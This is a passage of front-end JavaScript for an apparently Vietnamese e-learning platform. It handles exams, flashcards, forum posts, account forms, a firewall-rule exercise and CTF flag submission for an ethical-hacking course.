    MODAL = { html: `<div class="row between"><h2>Đổi tên hiển thị</h2><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div><form class="stack" data-form="rename" data-id="${r.id}"><label class="field" for="rn">Họ tên<input type="text" id="rn" value="${esc(r.name)}" maxlength="60" required></label><div class="row"><button class="btn">Lưu</button><button type="button" class="btn ghost" data-act="modalclose">Hủy</button></div></form>` }; render(); const f = $('#rn'); if (f) f.select(); },
  copycred() { const t = MODAL && MODAL.text; if (!t) return; (navigator.clipboard ? navigator.clipboard.writeText(t) : Promise.reject()).then(() => toast('Đã sao chép'), () => toast('Trình duyệt không cho sao chép. Hãy bôi đen bảng rồi sao chép.')); },
  xmode(el) { XS.mode = el.dataset.v; render(); },
  async pick(el) { const k = Number(el.dataset.k), i = X.i; if (X.checked[i]) return; armed = false;
    if (X.mode === 'practice') { try { const r = await exApi('check', { id: X.id, i, pick: k }); X.picks[i] = r.pick; X.checked[i] = r; } catch (e) { toast(e.message); } } else X.picks[i] = k;
    render(); },
  xgo(el) { X.i = Math.max(0, Math.min(X.items.length - 1, X.i + Number(el.dataset.d))); render(); },
  xjump(el) { X.i = Number(el.dataset.n); render(); },
  xflag() { X.flags[X.i] = !X.flags[X.i]; render(); },
  xsubmit() { const left = X.picks.filter(p => p === null).length; if (left && !armed) { armed = true; return render(); } submitExam(); },
  xnew(el, e) { if (e) e.preventDefault(); X = { phase: 'setup' }; location.hash = '#/thi-thu'; render(); },
  xquit(el, e) { e.preventDefault(); toast('Bài đang làm dở. Bấm Nộp bài để kết thúc.'); },
  xleave() { toast('Bài vẫn được giữ. Vào lại mục Thi thử để làm tiếp.'); location.hash = X.course ? '#/lo-trinh' : '#/tong-quan'; },
  xfilter(el) { X.filter = el.dataset.v; render(); },
  sort(el) { sortKey = el.dataset.k; render(); },
  tome() { const r = $('#board-me'); if (r) r.scrollIntoView({ behavior: 'smooth', block: 'center' }); },
  labreset() { T = newTerm(); render(); },
  termfocus() { if (!String(window.getSelection())) { const i = $('#term-in'); if (i) i.focus(); } },
  fwadd() { if (FW.rules.length < 10) FW.rules.push({ act: 'ALLOW', src: 'any', port: '80' }); FW.res = null; render(); },
  fwdel(el) { FW.rules.splice(Number(el.dataset.i), 1); FW.res = null; render(); },
  fwup(el) { const i = Number(el.dataset.i); [FW.rules[i - 1], FW.rules[i]] = [FW.rules[i], FW.rules[i - 1]]; FW.res = null; render(); },
  async fwtest() { try { const r = await api('scn', { id: 'fw', answer: { rules: FW.rules } }); FW.res = r.results; FW.flag = r.flag || ''; if (r.ok) { if (D.ov) D.ov.progress.scn = r.done; toast('Đạt cả 10 gói thử'); refreshOv(); } render(); } catch (e) { toast(e.message); } },
  async sccheck(el) { const s = el.dataset.s; try { const r = await api('scn', { id: s, answer: SC[s] }); SC.msg[s] = r.msg; SC.ok[s] = r.ok; if (r.ok) { if (D.ov) D.ov.progress.scn = r.done; refreshOv(); } render(); } catch (e) { toast(e.message); } }
};
document.addEventListener('click', e => { const el = e.target.closest('[data-act]'); if (el && ACT[el.dataset.act]) ACT[el.dataset.act](el, e); });
document.addEventListener('keydown', e => {
  if (e.key === 'Escape' && MODAL) { MODAL = ''; render(); return; }
  if (e.key === 'Enter' && e.target.matches('tr.click')) { ACT[e.target.dataset.act](e.target, e); return; }
  if (route === 'flashcard' && FL.phase === 'play' && !e.metaKey && !e.ctrlKey && !/^(INPUT|TEXTAREA|SELECT)$/.test(e.target.tagName)) {
    if (e.key === 'ArrowRight') { e.preventDefault(); flashFly(1); return; }
    if (e.key === 'ArrowLeft') { e.preventDefault(); flashFly(-1); return; }
    if (e.key === ' ' || e.key === 'ArrowUp' || e.key === 'ArrowDown' || (e.key === 'Enter' && !e.target.matches('button'))) { e.preventDefault(); flashFlip(); return; }
  }
  if (route === 'thi-thu' && X.phase === 'run' && !e.metaKey && !e.ctrlKey && !e.altKey && !/^(INPUT|TEXTAREA|SELECT)$/.test(e.target.tagName)) {
    const k = e.key.toLowerCase(), idx = 'abcd'.indexOf(k) >= 0 ? 'abcd'.indexOf(k) : '1234'.indexOf(k);
    if (k.length === 1 && idx >= 0) { const b = document.querySelector(`.opt[data-k="${idx}"]`); if (b && !b.disabled) { e.preventDefault(); ACT.pick(b); } return; }
    if (e.key === 'ArrowLeft' || e.key === 'ArrowRight') { e.preventDefault(); ACT.xgo({ dataset: { d: e.key === 'ArrowLeft' ? -1 : 1 } }); return; }
    if (k === 'f' && X.mode === 'exam') { e.preventDefault(); ACT.xflag(); return; }
    if (e.key === 'Enter' && X.mode === 'practice' && X.checked[X.i] && !e.target.matches('button')) { e.preventDefault(); ACT.xgo({ dataset: { d: 1 } }); return; }
  }
  if (e.target.id !== 'term-in') return;
  if (e.key === 'ArrowUp') { e.preventDefault(); if (T.hi > 0) e.target.value = T.hist[--T.hi]; }
  else if (e.key === 'ArrowDown') { e.preventDefault(); T.hi = Math.min(T.hist.length, T.hi + 1); e.target.value = T.hist[T.hi] || ''; }
});
document.addEventListener('change', e => { const el = e.target.closest('[data-chg]'); if (!el) return; const k = el.dataset.chg;
  if (k === 'fw') { FW.rules[Number(el.dataset.i)][el.dataset.k] = el.value; FW.res = null; }
  else if (k === 'sc') SC[el.dataset.o][el.dataset.k] = el.value;
  else if (k === 'xs') XS[el.dataset.k] = el.value;
  else if (k === 'fs') FS[el.dataset.d][el.dataset.k] = el.value;
  else if (k === 'acstsel') { AC.st = el.value; render(); }
  else if (k === 'hvstsel') { HV.st = el.value; render(); }
  else if (k === 'asgcls') { ASF.cls = el.value; render(); }
  else if (k === 'cls') { CLS = el.value; try { localStorage.setItem('ce-class', CLS); } catch (x) {} delete D.sum; delete D.board; render(); }
  else if (k === 'uaddcls') { if (el.value) userAction(el.dataset.id, 'addclass', { classId: el.value }).then(r => { if (r) { delete D.classes; delete D.acourses; toast('Đã ghi danh vào lớp'); render(); } }); }
  else if (k === 'course') { setCourse(el.value); delete D.sum; navOpen = false; location.hash = '#/'; render(); }
  else if (k === 'space') { setClass(el.value); FO.listKey = ''; navOpen = false; location.hash = '#/'; render(); } });
document.addEventListener('change', e => { const el = e.target;
  if (el.dataset && el.dataset.he) { heSet(el.dataset.he, el.value); hePreview(); const s = el.previousElementSibling; if (s && s.classList.contains('he-ic')) s.outerHTML = `<span class="he-ic">${ic(el.value)}</span>`; return; }
  if (el.id === 'fo-img-c' || el.id === 'fo-img-r') { const fs = el.files; el.value = ''; if (fs && fs.length) foUpload(fs, el.id === 'fo-img-r'); return; }
  if (el.id === 'home-img-up') { const fs = el.files; el.value = ''; if (fs && fs.length) ACT.homeImgUpload(fs); } });
document.addEventListener('paste', e => { const el = e.target;
  if (el.id !== 'fo-c' && el.id !== 'fo-r') return;
  const imgs = [...((e.clipboardData && e.clipboardData.items) || [])].filter(i => i.kind === 'file' && /^image\//.test(i.type)).map(i => i.getAsFile()).filter(Boolean);
  if (imgs.length) { e.preventDefault(); foUpload(imgs, el.id === 'fo-r'); } });
document.addEventListener('input', e => { const el = e.target;
  if (el.dataset && el.dataset.he) { heSet(el.dataset.he, el.value); hePreview(); return; }
  if (el.matches('input[data-chg="sc"]')) SC[el.dataset.o][el.dataset.k] = el.value;
  else if (el.id === 'cmt-n') CMT.draft = el.value; else if (el.id === 'cmt-r') CMT.rdraft = el.value;
  else if (el.id === 'hv-q') { HV.q = el.value; render(); }
  else if (el.id === 'ac-q') { AC.q = el.value; render(); }
  else if (el.id === 'asg-q') { ASF.q = el.value; render(); }
  else if (el.id === 'pr-p') { prSave(); prLive(); }
  else if (el.id === 'fo-q') foSearch(el.value); else if (el.id === 'fo-t') FO.dT = el.value; else if (el.id === 'fo-b') FO.dB = el.value; else if (el.id === 'fo-c') FO.dC = el.value; else if (el.id === 'fo-r') FO.dR = el.value;
  if (el.classList && el.classList.contains('fo-mn')) mnCheck(el); });
document.addEventListener('keydown', e => {
  const el = e.target; if (!el.classList || !el.classList.contains('ctm-in') || (e.key !== 'ArrowUp' && e.key !== 'ArrowDown')) return;
  const st = TM[el.dataset.id]; if (!st || !st.hist.length) return; e.preventDefault();
  st.hi = Math.max(0, Math.min(st.hist.length, st.hi + (e.key === 'ArrowUp' ? -1 : 1))); el.value = st.hist[st.hi] || '';
});
document.addEventListener('submit', async e => {
  e.preventDefault(); const f = e.target, k = f.dataset.form, btn = f.querySelector('button:not([type=button])');
  if (btn && btn.disabled) return;
  const busy = v => { if (btn) btn.disabled = v; };
  if (k === 'login') {
    const username = $('#lg-u').value.trim(), password = $('#lg-p').value;
    if (!username || !password) { loginErr = 'Hãy nhập tên đăng nhập và mật khẩu.'; render(); return; }
    busy(true); try { const d = await api('login', { username, password }); ME = d.user; MODS = d.modules; DOMS = d.domains || []; loginErr = ''; D = {}; history.replaceState(null, '', '#/'); render(); loadNotifs(); }
    catch (err) { loginErr = err.message; render(); const u = $('#lg-u'); if (u) u.value = username; const p = $('#lg-p'); if (p) p.focus(); }
  } else if (k === 'register') {
    regVals = { code: $('#rg-code').value.trim(), name: $('#rg-name').value.trim(), username: $('#rg-u').value.trim().toLowerCase() };
    const pw = $('#rg-p').value, rp = $('#rg-r').value;
    const bad = m => { regErr = m; render(); };
    if (!regVals.code || !regVals.name || !regVals.username || !pw) return bad('Hãy điền đủ mã lớp, họ tên, tên đăng nhập và mật khẩu.');
    if (!/^[a-z0-9._-]{3,32}$/.test(regVals.username)) return bad('Tên đăng nhập chỉ gồm a-z, 0-9, dấu . _ - và dài 3-32 ký tự.');
    if (pw.length < 8) return bad('Mật khẩu cần ít nhất 8 ký tự.');
    if (pw !== rp) return bad('Hai lần nhập mật khẩu không khớp.');
    busy(true); try { const d = await api('register', Object.assign({ password: pw }, regVals)); ME = d.user; MODS = d.modules; DOMS = d.domains || []; regErr = ''; regVals = {}; D = {}; history.replaceState(null, '', '#/'); loadNotifs(); toast('Chào mừng bạn vào ' + (ME.className || 'lớp')); render(); }
    catch (err) { bad(err.message); }
  } else if (k === 'clsnew' || k === 'clsedit') {
    const p = k === 'clsnew' ? 'cn' : 'ce', body = { action: k === 'clsnew' ? 'create' : 'update', id: f.dataset.id, name: $('#' + p + '-n').value, code: $('#' + p + '-c').value, courseId: ($('#' + p + '-k') || {}).value, free: ($('#' + p + '-f') || {}).checked };
    busy(true); if (await clsAction(body)) { MODAL = ''; if (k === 'clsnew') CLS_NEW = false; toast(k === 'clsnew' ? 'Đã tạo lớp' : 'Đã lưu'); render(); } else busy(false);
  } else if (k === 'pw') {
    const p = f.dataset.p, cur = $('#' + p + '-c').value, nx = $('#' + p + '-n').value, rp = $('#' + p + '-r').value;
    const fail = m => { if (p === 'fc') { pwErr = m; render(); } else toast(m); };
    if (nx.length < 8) return fail('Mật khẩu mới cần ít nhất 8 ký tự.');
    if (nx !== rp) return fail('Hai lần nhập mật khẩu mới không khớp.');
    busy(true); try { const d = await api('password', { current: cur, next: nx }); ME = d.user; pwErr = ''; MODAL = ''; toast('Đã đổi mật khẩu'); render(); } catch (err) { busy(false); fail(err.message); }
  } else if (k === 'exam') { busy(true); await startExam(); busy(false); }
  else if (k === 'term') { const i = $('#term-in'); const v = i.value; i.value = ''; runCmd(v); }
  else if (k === 'cterm') {
    const id = f.dataset.id, cid = f.dataset.c, store = D[ctfKey(cid)], c = store && store.items.find(x => x.id === id), inp = $('input', f), line = inp.value.trim(); if (!c) return;
    const st = tmState(c); inp.value = '';
    tmPrint(id, `<span class="tm-ps">${tmPs(c)}</span> ${esc(line)}`); if (!line) return;
    st.hist.push(line); st.hi = st.hist.length;
    if (/^(clear|cls)$/i.test(line)) { st.out = []; const o = document.getElementById('tm-' + id); if (o) o.innerHTML = ''; return; }
    const r = tmRun(c, line);
    if (r && typeof r === 'object') {
      if (!r.submit) return tmPrint(id, 'Cú pháp: submit EDU{...}');
      const was = c.solved;
      busy(true); try { const x = await api('ctf', { course: cid, id, flag: r.submit });
        if (x.ok && was) { tmPrint(id, '<span class="tm-ok">[+] Flag chính xác! Bạn đã giải bài này rồi — không cộng thêm điểm.</span>'); }
        else if (x.ok) { tmPrint(id, `<span class="tm-ok">[+] Flag chính xác! +${c.pts} điểm</span>`); c.solved = true; delete ctfMsg[id]; delete D.board; toast('Chính xác, +' + c.pts + ' điểm'); render(); }
        else tmPrint(id, '<span class="tm-bad">[-] Flag chưa đúng. Thử lại hoặc gõ help.</span>');
      } catch (err) { tmPrint(id, '<span class="tm-bad">' + esc(err.message) + '</span>'); } busy(false);
      const n = document.getElementById('tmi-' + id); if (n) n.focus(); return;
    }
    if (r) tmPrint(id, esc(r)); inp.focus();
  }
  else if (k === 'flag') {
    const id = f.dataset.id, v = $('input', f).value.trim();
    if (!v) { ctfMsg[id] = 'Hãy nhập flag.'; return render(); }
    const cid = f.dataset.c, store = cid ? D[ctfKey(cid)] : D.ctf;
    busy(true); try { const r = await api('ctf', cid ? { course: cid, id, flag: v } : { id, flag: v }); if (r.ok) { const c = store.items.find(x => x.id === id); const was = c.solved; c.solved = true; delete ctfMsg[id]; if (was) toast('Chính xác — đã giải trước đó, không cộng thêm điểm.'); else { toast('Chính xác, +' + c.pts + ' điểm'); delete D.board; if (cid) { if (c.cat === 'lab') { delete D.ctf; delete D.ov; } } else { delete D[ctfKey('ethical-hacking')]; refreshOv(); } } } else ctfMsg[id] = `Chưa đúng. Kiểm tra lại định dạng EDU{...}.`; } catch (err) { toast(err.message); }
    render();
  } else if (k === 'prompt') { busy(true); await prSubmit(); busy(false);
  } else if (k === 'mkusers') {
    busy(true); try { const r = await api('admin/users', { lines: $('#mk-l').value, classId: ($('#mk-c') || {}).value }); delete D.sum; delete D.acourses; delete D.classes; if (r.created.length || (r.added && r.added.length)) AC.open = false; credModal(r.created, r.errors, r.created.length ? `Đã tạo ${r.created.length} tài khoản` : r.added && r.added.length ? 'Đã ghi danh học viên có sẵn' : 'Chưa tạo được tài khoản nào'); if (r.added && r.added.length) toast(`Đã thêm ${r.added.length} học viên có sẵn vào lớp`); } catch (err) { busy(false); toast(err.message); }
  } else if (k === 'cmt') {
    const parent = f.dataset.parent || '', ta = $('textarea', f), text = ta.value.trim(); if (!text) { toast('Hãy nhập nội dung.'); return; }
    busy(true); try { const r = await api('comment', { vid: CMT.vid, text, parent }); CMT.items = (CMT.items || []).concat(r.item); if (parent) { CMT.reply = ''; CMT.rdraft = ''; } else CMT.draft = ''; paintCmt(); toast('Đã gửi bình luận'); } catch (err) { busy(false); toast(err.message); }
  } else if (k === 'fonew') {
    const c = curCourse(), title = $('#fo-t').value.trim(), body = $('#fo-b').value.trim();
    if (title.length < 5) return toast('Tiêu đề cần ít nhất 5 ký tự.'); if (body.length < 10) return toast('Hãy mô tả nội dung (ít nhất 10 ký tự).');
    busy(true); try { const r = await api('thread', { course: c && c.id, title, body }); FO.compose = false; FO.dT = FO.dB = ''; FO.listKey = ''; toast('Đã đăng chủ đề'); location.hash = '#/thao-luan/' + r.id; } catch (err) { busy(false); toast(err.message); }
  } else if (k === 'fopost') {
    const reply = f.dataset.reply || '', text = f.querySelector('textarea').value.trim(), imgs = reply ? FO.rImgs : FO.imgs;
    if (!text && !imgs.length) return toast('Hãy nhập nội dung hoặc đính kèm ảnh.');
    busy(true); try { const r = await api('thread/post', { id: FO.tid, text, reply, imgs }); if (reply) { FO.dR = ''; FO.reply = null; FO.rImgs = []; } else { FO.dC = ''; FO.imgs = []; } FO.jump = r.id; FO.listKey = ''; toast('Đã gửi bình luận'); foOpen(FO.tid); } catch (err) { busy(false); toast(err.message); }
  } else if (k === 'foedit') {
    const kind = f.dataset.kind, id = f.dataset.id;
    if (kind === 'th') {
      const title = $('#fo-et').value.trim(), body = $('#fo-eb').value.trim();
      if (title.length < 5) return toast('Tiêu đề cần ít nhất 5 ký tự.'); if (body.length < 10) return toast('Nội dung cần ít nhất 10 ký tự.');
      busy(true); try { await api('thread/edit', { id, title, body }); FO.edit = ''; FO.dE = FO.dE2 = ''; FO.listKey = ''; toast('Đã lưu chủ đề'); foOpen(FO.tid); } catch (err) { busy(false); toast(err.message); }
    } else {
      const text = f.querySelector('textarea').value.trim(); if (!text) return toast('Hãy nhập nội dung bình luận.');
      busy(true); try { await api('thread/post/edit', { id, text }); FO.edit = ''; FO.dE = ''; FO.listKey = ''; toast('Đã lưu bình luận'); foOpen(FO.tid); } catch (err) { busy(false); toast(err.message); }
    }
  } else if (k === 'join') {
    const code = $('#jn-c').value.trim(); if (!code) return toast('Hãy nhập mã lớp.');
    busy(true); try { const r = await api('join', { code }); ME = r.user; delete D.courses; delete D.catalog; delete D.sum; if (r.course) { const k = (ME.classes || []).filter(x => x.courseId === r.course).pop(); if (k) setClass(k.id); else setCourse(r.course); } toast('Đã tham gia khóa học'); loadNotifs(); location.hash = r.course ? '#/gioi-thieu' : '#/'; render(); } catch (err) { busy(false); toast(err.message); }
  } else if (k === 'crsnew' || k === 'crsedit') {
    const p = k === 'crsnew' ? 'kn' : 'ke', body = { action: k === 'crsnew' ? 'create' : 'update', id: f.dataset.id, name: $('#' + p + '-n').value, desc: $('#' + p + '-d').value };
    busy(true); if (await crsAction(body)) { MODAL = ''; if (k === 'crsnew') CRS_NEW = false; toast(k === 'crsnew' ? 'Đã tạo khóa học. Vào Lớp học để mở lớp cho khóa này.' : 'Đã lưu'); render(); } else busy(false);
  } else if (k === 'vidnew' || k === 'videdit') {
    const p = k === 'vidnew' ? 'vn' : 've', body = { action: k === 'vidnew' ? 'create' : 'update', id: f.dataset.id, courseId: f.dataset.c, url: $('#' + p + '-u').value, title: $('#' + p + '-t').value, topic: $('#' + p + '-p').value, desc: $('#' + p + '-d').value, notify: k === 'vidnew' ? $('#vn-notify').checked : false };
    busy(true); if (await vidAction(body)) { MODAL = ''; toast(k === 'vidnew' ? 'Đã thêm video' : 'Đã lưu'); render(); } else busy(false);
  } else if (k === 'rename') {
    busy(true); if (await userAction(f.dataset.id, 'rename', { name: $('#rn').value })) { MODAL = ''; toast('Đã đổi tên'); render(); } else busy(false);
  }
});

/* ---------- tooltip (dùng textContent, không chèn HTML) ---------- */
const TIP = document.createElement('div'); TIP.id = 'tip'; TIP.setAttribute('role', 'tooltip'); document.body.appendChild(TIP);
function showTip(el) {
  const [v, l] = String(el.dataset.tip).split('|'); TIP.textContent = '';
  const st = document.createElement('strong'); st.textContent = v; TIP.appendChild(st);
  if (l) { const sp = document.createElement('span'); sp.className = 'muted'; sp.textContent = l; TIP.appendChild(sp); }
  TIP.classList.add('show'); const r = el.getBoundingClientRect(), tw = TIP.offsetWidth, th = TIP.offsetHeight;
  let x = r.left + r.width / 2 - tw / 2, y = r.top - th - 8; if (y < 6) y = r.bottom + 8;
  TIP.style.left = Math.max(6, Math.min(window.innerWidth - tw - 6, x)) + 'px'; TIP.style.top = y + 'px';
}
const hideTip = () => TIP.classList.remove('show');
document.addEventListener('pointerover', e => { const el = e.target.closest && e.target.closest('[data-tip]'); if (el) showTip(el); else hideTip(); });
document.addEventListener('focusin', e => { const el = e.target.closest && e.target.closest('[data-tip]'); if (el) showTip(el); else hideTip(); });
window.addEventListener('scroll', hideTip, { passive: true });

/* ---------- đồng hồ ---------- */
function tick() {
  const t = $('[data-deadline]'); if (!t) return;
  const left = Math.max(0, Number(t.dataset.deadline) - Date.now()), m = Math.floor(left / 60000), s = Math.floor(left % 60000 / 1000);
  t.textContent = m + ':' + String(s).padStart(2, '0'); t.classList.toggle('low', left < 60000);
  if (left <= 0 && X.phase === 'run' && X.mode === 'exam' && !X.busy) { toast('Hết giờ, bài đã được nộp.'); submitExam(); }
}
setInterval(tick, 250);

/* ---------- khởi động ---------- */
/* cầu nối cho module phụ (mobile.js) */
window.CE = { ICONS, VIEWS, ACT, esc, toast, bar, ic, render, BRAND, api, curCourse: () => curCourse(), curClass: () => curClass(), modal: (html, wide) => { MODAL = { html, wide: !!wide }; render(); }, get arg() { return arg; }, get ME() { return ME; } };
(async () => {
  try { const d = await api('me'); ME = d.user; MODS = d.modules; DOMS = d.domains || []; } catch (e) { ME = null; }
  render(); loadNotifs();
})();
})();
